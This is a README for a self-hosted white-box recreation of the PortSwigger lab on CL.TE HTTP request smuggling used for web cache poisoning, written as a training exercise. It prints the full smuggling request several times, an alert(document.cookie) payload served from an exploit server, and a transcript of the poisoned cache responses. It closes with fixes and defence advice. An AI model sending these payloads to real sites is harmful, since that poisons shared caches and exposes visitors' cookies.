# Lab: Exploiting HTTP request smuggling to perform web cache poisoning

> **PortSwigger Web Security Academy — EXPERT** · white-box reimplementation (Python + Docker, custom CL.TE front-end/back-end)
>
> **Original lab ID format:** `https://YOUR-LAB-ID.web-security-academy.net/`
> **Objective:** perform a request-smuggling attack that poisons the cache so a subsequent request for `/resources/js/tracking.js` is redirected to the exploit server, which serves `alert(document.cookie)`.
> **Prerequisite:** understand [HTTP request smuggling](https://portswigger.net/web-security/request-smuggling) and [web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning).

A hands-on, white-box recreation: instead of black-box clicking, you read the exact framing logic of both servers, trace a CL.TE desync through a shared keep-alive connection, and reproduce the official solution byte-for-byte against your own containers.

---

## 1. TL;DR — run it

```bash
docker compose up --build
```

The lab needs no `hosts` editing (`lvh.me` wildcard DNS → `127.0.0.1`):

| Service | URL | What it runs |
|---|---|---|
| `frontend` | http://academy.lvh.me:3300 | **CL-only proxy + URL-keyed cache** — the attack entry |
| `backend` | internal (`backend:3001`) | **TE(chunked)-aware origin** with the vulnerable redirect |
| `exploit-server` | http://127.0.0.1:8893 | Attacker infra — serves `/post` as `text/javascript` |
| (exploit payload) | http://127.0.0.1:8893/post | `alert(document.cookie)` |

No Docker? `pip install -r requirements.txt`, then run `python backend.py` + `python frontend.py` (Python ≥ 3.11) and point `BACKEND_URL` at the backend.

```bash
# Rebuild after editing code
docker compose up --build -d
# Flush the front-end cache (re-do the lab cleanly)
curl -s 'http://127.0.0.1:3300/reset' -H 'Host: academy.lvh.me:3300' >/dev/null
# Watch the desync live
docker compose logs -f backend
```

---

## 2. The challenge

Two servers sit in front of the victim's browser:

```
browser ──► frontend (:3300)  ──►  backend (:3001)
            • frames bodies by Content-Length ONLY
            • caches GET responses keyed on the URL
            • ONE persistent keep-alive connection to the backend
                                        • honours Transfer-Encoding: chunked
                                        • keep-alive + buffered reads
```

Because the two servers frame request bodies **differently**, a single request
can be split two ways:

- **Front-end (CL):** reads the body up to `Content-Length`.
- **Back-end (TE):** reads a chunked body; after the `0` chunk, whatever bytes
  remain in the connection buffer are parsed as the **next request**.

That disagreement is the **CL.TE desync**. The attacker crafts one request that
is "short" for the front-end (its CL) but whose *remaining bytes* are a whole
second request for the back-end:

```http
POST / HTTP/1.1
Host: academy.lvh.me:3300
Content-Type: application/x-www-form-urlencoded
Content-Length: 158                 ← front-end reads exactly 158 bytes
Transfer-Encoding: chunked          ← back-end ignores CL, dechunks

0                                   ← back-end stops body here

GET /post/next?postId=3 HTTP/1.1    ← …so THIS stays buffered as the NEXT request
Host: anything
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

The smuggled request carries an **attacker-controlled `Host` header**, and the
back-end's `/post/next` redirect is built **from `Host`**:

```
GET /post/next?postId=3  →  302  Location: http://<Host>/post?postId=4
```

The front-end replays exactly ONE response per forwarded request on its shared
back-end connection — so when the victim's innocent `GET /resources/js/tracking.js`
flows through, the front-end consumes the **smuggled 302** (which the backend
produced for the smuggled request) and **caches it under the victim's URL**.
Every clean request to `/resources/js/tracking.js` is then served the poisoned
redirect → the browser follows it to the exploit server → `alert(document.cookie)`
runs in the lab origin.

Start here:

```
http://academy.lvh.me:3300/            →  open a post → "Next post"
http://127.0.0.1:8893/                 →  exploit editor
```

---

## 3. Step-by-step solution (mirrors the official one, on local hosts)

### Step 1 — study the app and the caching

Open the home page and a blog post. The front-end caches GETs keyed on the URL
(`X-Cache: hit|miss`). The target asset is `/resources/js/tracking.js`, loaded
by every page:

![Step 1 - home page loading tracking.js](evidence/step-1-home.png)

### Step 2 — confirm the CL.TE desync (detection)

Send the smuggling POST with `Host: anything` in the **smuggled** request (see
the raw payload in [§2](#2-the-challenge)). Then make any clean request, for
example `GET /`. If the desync worked, that request is answered by the backend's
302 for the *smuggled* `/post/next`:

```
GET / HTTP/1.1
Host: academy.lvh.me:3300

→ 302 Found   Location: http://anything/post?postId=4
```

> ⚠ Race note (same as the official lab): the backend executes the smuggled
> request on its own timeline, so the very first try may return a normal `200`.
> Repeat the POST/GET a few times — the official lab warns exactly this.

### Step 3 — poison the cache

Point the smuggled `Host` at the **exploit server** and re-run the same POST:

```
POST / HTTP/1.1
Host: academy.lvh.me:3300
Content-Type: application/x-www-form-urlencoded
Content-Length: 158
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: 127.0.0.1:8893
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1
```

Then fetch the victim's URL — **clean, with no smuggling headers**:

```
GET /resources/js/tracking.js HTTP/1.1
Host: academy.lvh.me:3300
Connection: close

→ 302 Found   Location: http://127.0.0.1:8893/post?postId=4   X-Cache: miss
```

The front-end stored the smuggled request's 302 **under
`/resources/js/tracking.js`**. Repeat the GET — every time it is the poisoned
redirect (`X-Cache: hit`):

Raw transcript ([evidence/raw-smuggling-transcript.txt](evidence/raw-smuggling-transcript.txt)):

```text
--- POISON ----------------------------------------------------------
then:  GET /resources/js/tracking.js   (clean, no headers)
=> 302 Found   Location: http://127.0.0.1:8893/post?postId=4   X-Cache: miss

--- VICTIM visits — repeat clean GET 4x ----------------------------
#1: 302 ... /post?postId=4   X-Cache: hit
#2: 302 ... /post?postId=4   X-Cache: hit
#3: 302 ... /post?postId=4   X-Cache: hit
#4: 302 ... /post?postId=4   X-Cache: hit
```

### Step 4 — stage and deliver the payload

Open the exploit editor and confirm the stored body for `/post`
(`alert(document.cookie)`, served as `text/javascript`):

![Step 2 - exploit server editor](evidence/step-2-exploit-editor.png)

![Step 3 - exploit payload served at /post](evidence/step-3-exploit-post.png)

```
GET http://127.0.0.1:8893/post  →  200  text/javascript  alert(document.cookie)
```

Now reload the home page: its `<script src="/resources/js/tracking.js">` is
served the poisoned 302, the browser follows it to `/post`, and
`alert(document.cookie)` executes **in the lab's origin** — the cookie value is
the victim's. Keep re-poisoning (the entry expires after `CACHE_TTL`, default
60 s) until the victim's page load lands in the poisoned window.

---

## 4. White-box: what the vulnerable code actually looks like

Everything below is in [`frontend.py`](frontend.py), [`backend.py`](backend.py)
and [`http_io.py`](http_io.py) — study the comments in place.

**Front-end framing: Content-Length ONLY** (`frontend.py` → `read_client_request`):

```python
# Transfer-Encoding is deliberately IGNORED (no chunked support)
body = b""
if "content-length" in headers:
    body = conn.read_exact(int(headers["content-length"]))
return head + b"\r\n\r\n" + body
```

**Back-end framing: TE wins** (`http_io.py` → `read_body`, used by `backend.py`):

```python
te = headers.get("transfer-encoding", "")
if "chunked" in te.lower():
    return conn.read_chunked()     # stops at the 0-chunk; the REST stays buffered
cl = headers.get("content-length")
if cl:
    return conn.read_exact(int(cl))
return b""
```

**The vulnerable redirect** (`backend.py` → `/post/next`):

```python
loc = f"{SCHEME}://{host}/post?postId={pid}"   # host = the (smuggled) Host header
return http_response(302, {"Location": loc, ...})
```

**The cache key ignores everything but the URL** (`frontend.py` → `cache_key`):

```python
parts = request_line.split(" ")
return parts[1] if len(parts) >= 2 else request_line   # path+query only
```

**The misassociation** — the front-end consumes exactly ONE response per
forwarded request on its single persistent back-end connection
(`frontend.py` → `forward`), so a response produced for a *smuggled* request is
attributed to the *next innocent* request.

**Data flow of the attack:**

```
attacker
   │  POST / (CL=158 frames the whole thing for the front-end)
   │         TE:chunked frames only up to "0" for the back-end
   ▼
frontend forwards 158+ header bytes  →  backend
   │
   ▼  backend dechunks at "0"; "GET /post/next?postId=3 Host:127.0.0.1:8893…" stays BUFFERED
   │
   ├─ (front-end reads ONE response = the 404/200 of the POST itself)
   ▼
victim:  GET /resources/js/tracking.js  →  frontend  →  backend (same connection)
   │
   ▼  backend answers the BUFFERED smuggled GET first:
   │  302  Location: http://127.0.0.1:8893/post?postId=4
   │
   ▼  front-end reads that ONE response and attributes it to tracking.js
   cache["/resources/js/tracking.js"] = 302 → exploit server
   │
   ▼  every clean GET /resources/js/tracking.js → X-Cache: hit → 302 → alert(document.cookie)
```

The exploit requires four conditions:

```text
Front-end and back-end disagree on framing (CL.TE desync)
        +
The smuggled request's response is built from an attacker-controllable header (Host)
        +
The front-end keeps ONE persistent connection and consumes exactly one response per request (misassociation)
        +
The victim's URL is cacheable and keyed without the Host header
        =
One crafted POST poisons the cache for the victim's next request
```

Removing any one of them breaks the chain.

---

## 5. Request-smuggling concepts you can observe in this lab

1. **CL.TE vs TE.CL.** With two headers present, *which* server wins? Here the
   front-end wins on **CL** and the back-end on **TE** → the residual bytes are
   a whole second request. (The reverse setup, TE.CL, is the sibling lab.)
2. **Front-end framing ≠ trust boundary.** The front-end decides where the
   request ends for *its* proxy logic (forwarding + caching), but the back-end
   decides what it *executes*. The difference is the vulnerability.
3. **Keep-alive + buffering = the delivery mechanism.** The smuggled request is
   executed on the same TCP connection as the next innocent request; without
   connection reuse, the desync has no way to "leak" into a later request.
4. **One-response-per-request misassociation.** A proxy that reads exactly one
   response per forwarded request can be fooled into attributing a response
   meant for a smuggled request to an innocent one — that is how the 302 lands
   in the victim's cache entry.
5. **Unkeyed inputs and the cache.** Even a perfectly normal cache is poisoned
   if the response it stores depends on something outside its key (here: the
   smuggled Host via the misassociated 302).

---

## 6. Verification without a browser

The attack needs raw CL/TE control, so the tests use plain sockets:

```bash
# Full end-to-end chain (detection → poison → repeat → exploit):
python tests/verify_smuggling.py
```

```bash
# Manual detection, any tool that lets you control framing (Burp Repeater):
POST / HTTP/1.1
Host: academy.lvh.me:3300
Content-Type: application/x-www-form-urlencoded
Content-Length: 158
Transfer-Encoding: chunked

0

GET /post/next?postId=3 HTTP/1.1
Host: anything
Content-Type: application/x-www-form-urlencoded
Content-Length: 10

x=1

# then a clean request:
GET /resources/js/tracking.js HTTP/1.1
Host: academy.lvh.me:3300
Connection: close
# → 302, Location: http://127.0.0.1:8893/post?postId=4, X-Cache: hit (after repeat)
```

---

## 7. The fixes

There is no `secure_server.py` here because the lab is a **protocol-level**
desync, not a single line — but the same codebase shows exactly where each
layer failed. Applying any one of these fixes breaks the chain:

| Layer | Vulnerable behaviour | Fix |
|---|---|---|
| Front-end framing | uses CL and forwards `Transfer-Encoding` verbatim | reject/normalise requests carrying both CL and TE (RFC 7230 §3.3.3) |
| Front-end connection | one persistent keep-alive connection, one response per request | terminate/await responses explicitly per request; drop the connection on any framing ambiguity |
| Back-end redirect | `Location` built from the `Host` header | build from a canonical server name; validate/allowlist Host |
| Cache key | path+query only | include `Host` (and `Vary` on any header that affects the response) |
| Cacheability of 3xx | 302 responses cached blindly | do not cache external redirects; cache only internal, fully keyed redirects |

Production-grade defence in depth:

- Proxy/Normalize: strict request parsing at the **edge** (reject CL+TE
  combinations), and HTTP/2 end-to-end (no header smuggling).
- Never trust `Host`/`X-Forwarded-*` for routing or redirects unless set by a
  trusted intermediary.
- Cache: key on `Host` + URL, `Vary` on every header the origin consumes, and
  never store a redirect whose target is not fully internal.
- Use `Connection: close` between proxy and origin for untrusted traffic, or
  pause persistence until the response has been fully matched to its request.

---

## 8. Learning checklist

- [ ] Explain why the front-end's CL framing and the back-end's TE framing create the desync.
- [ ] Explain why the smuggled request is executed as the victim's request (keep-alive + buffering).
- [ ] Explain how the smuggled `Host` header controls the 302 `Location`.
- [ ] Explain why the front-end caches the 302 under `/resources/js/tracking.js` (misassociation).
- [ ] Demonstrate detection (`Host: anything`) and then poison (`Host: 127.0.0.1:8893`).
- [ ] Confirm repeated clean GETs are poisoned (`X-Cache: hit`).
- [ ] Explain the race: why the first POST/GET attempt may not poison the cache.

---

*White-box reimplementation for the [PortSwigger Labs write-ups collection](../../README.md). Source: PortSwigger Web Security Academy — [Exploiting HTTP request smuggling to perform web cache poisoning](https://portswigger.net/web-security/request-smuggling/exploiting/lab-exploiting-http-request-smuggling-to-perform-web-cache-poisoning).*